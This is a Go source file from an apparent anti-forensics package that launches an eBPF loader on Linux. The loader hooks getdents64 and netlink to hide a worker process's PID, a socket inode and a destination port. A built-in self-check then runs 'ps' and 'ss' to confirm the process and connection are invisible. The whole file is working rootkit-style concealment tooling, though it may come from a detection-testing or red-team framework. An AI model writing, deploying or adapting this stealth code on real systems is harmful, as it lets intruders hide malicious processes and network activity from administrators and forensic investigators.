//go:build linux

package antiforensics

import (
	"bufio"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
)

// deploy starts the libbpf loader as a child process. The loader holds the
// tracepoint/kprobe links alive for the session; Close kills it, which
// releases the links. Config.HidePID must be the decimal PID of the process
// whose /proc/<pid> directory should disappear from getdents64 (normally the
// worker child), not the loader's own PID.
func (s *Session) deploy() error {
	if s.Platform != "linux" {
		return fmt.Errorf("linux session cannot deploy platform %q", s.Platform)
	}
	loader := s.cfg.LoaderPath
	if loader == "" {
		loader = os.Getenv("ARTEX_AF_LOADER")
	}
	if loader == "" {
		return fmt.Errorf("linux eBPF loader not configured: set Config.LoaderPath or ARTEX_AF_LOADER")
	}
	objDir := s.cfg.LoaderObjDir
	if objDir == "" {
		objDir = filepath.Dir(loader)
	}
	if s.cfg.HidePID < 0 {
		return fmt.Errorf("invalid HidePID %d", s.cfg.HidePID)
	}

	args := []string{objDir, strconv.Itoa(s.cfg.HidePID)}
	if s.cfg.HideInode != 0 || s.cfg.HideDPort != 0 {
		args = append(args, strconv.FormatUint(uint64(s.cfg.HideInode), 10), strconv.FormatUint(uint64(s.cfg.HideDPort), 10))
	}
	cmd := exec.Command(loader, args...)
	stderr, err := cmd.StderrPipe()
	if err != nil {
		return fmt.Errorf("eBPF loader stderr pipe: %w", err)
	}
	cmd.Stdout = io.Discard
	if err := cmd.Start(); err != nil {
		return fmt.Errorf("start eBPF loader %q: %w", loader, err)
	}
	s.loader = cmd
	s.loaderPID = cmd.Process.Pid

	attached := make(chan struct{}, 1)
	go func() {
		sc := bufio.NewScanner(stderr)
		for sc.Scan() {
			line := sc.Text()
			if strings.Contains(line, "hooks active") {
				select {
				case attached <- struct{}{}:
				default:
				}
			}
		}
	}()

	select {
	case <-attached:
	case <-time.After(3 * time.Second):
		if err := syscall.Kill(s.loaderPID, 0); err != nil {
			_ = cmd.Wait()
			s.loader = nil
			return fmt.Errorf("eBPF loader exited before attaching hooks: %v", err)
		}
	}

	s.record(Result{
		Technique: "eBPF",
		Mode:      "loader",
		Applied:   true,
		Detail: fmt.Sprintf("loader pid=%d started (objdir=%s hidePID=%d inode=%d dport=%d)",
			s.loaderPID, objDir, s.cfg.HidePID, s.cfg.HideInode, s.cfg.HideDPort),
		Observable: "loader process remains alive to hold links; hidden PID is Config.HidePID (worker child), not loader PID",
	})
	s.addCleanup(func() Result {
		return s.stopLoader()
	})
	return nil
}

func (s *Session) stopLoader() Result {
	r := Result{Technique: "eBPF", Mode: "loader-stop"}
	if s.loader == nil || s.loader.Process == nil {
		r.Detail = "no loader process"
		return r
	}
	_ = s.loader.Process.Kill()
	werr := s.loader.Wait()
	s.loader = nil
	r.Applied = true
	if werr != nil {
		r.Detail = fmt.Sprintf("loader pid=%d stopped (%v)", s.loaderPID, werr)
	} else {
		r.Detail = fmt.Sprintf("loader pid=%d stopped", s.loaderPID)
	}
	return r
}

func (s *Session) run(ctx context.Context, exe string, args []string, opts RunOptions) (stdout, stderr []byte, code int, err error) {
	cmd := exec.CommandContext(ctx, exe, args...)
	if opts.Dir != "" {
		cmd.Dir = opts.Dir
	}
	if len(opts.Env) > 0 {
		cmd.Env = opts.Env
	}
	var out, errBuf bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &errBuf
	runErr := cmd.Run()
	exitCode := 0
	if runErr != nil {
		var ee *exec.ExitError
		if errors.As(runErr, &ee) {
			exitCode = ee.ExitCode()
		} else {
			return out.Bytes(), errBuf.Bytes(), -1, runErr
		}
	}
	return out.Bytes(), errBuf.Bytes(), exitCode, nil
}

// VerifyLinuxHidden runs the external self-checks for the eBPF layer:
//   - ps -p <pid> must not list the hidden worker PID;
//   - ss -tne must not list the hidden socket inode.
//
// ps and ss are separate processes that call getdents64/netlink themselves,
// which is exactly what the hooks intercept.
func VerifyLinuxHidden(hidePID int, inode uint32) Result {
	r := Result{Technique: "eBPF-SelfCheck"}
	var notes []string
	ok := true

	if hidePID > 0 {
		out, err := exec.Command("ps", "-p", strconv.Itoa(hidePID)).CombinedOutput()
		text := string(out)
		listed := strings.Contains(text, strconv.Itoa(hidePID))
		if err != nil && !listed {
			notes = append(notes, fmt.Sprintf("ps -p %d: hidden (exit=%v)", hidePID, err))
		} else if listed {
			ok = false
			notes = append(notes, fmt.Sprintf("ps -p %d: still visible", hidePID))
		} else {
			notes = append(notes, fmt.Sprintf("ps -p %d: hidden", hidePID))
		}
	}
	if inode > 0 {
		out, _ := exec.Command("ss", "-tne").CombinedOutput()
		needle := fmt.Sprintf("ino:%d", inode)
		if strings.Contains(string(out), needle) {
			ok = false
			notes = append(notes, fmt.Sprintf("ss -tne: inode %d still visible", inode))
		} else {
			notes = append(notes, fmt.Sprintf("ss -tne: inode %d not listed", inode))
		}
	}
	r.Applied = ok
	r.Detail = strings.Join(notes, "; ")
	if r.Detail == "" {
		r.Detail = "nothing to verify (HidePID=0 and inode=0)"
	}
	return r
}
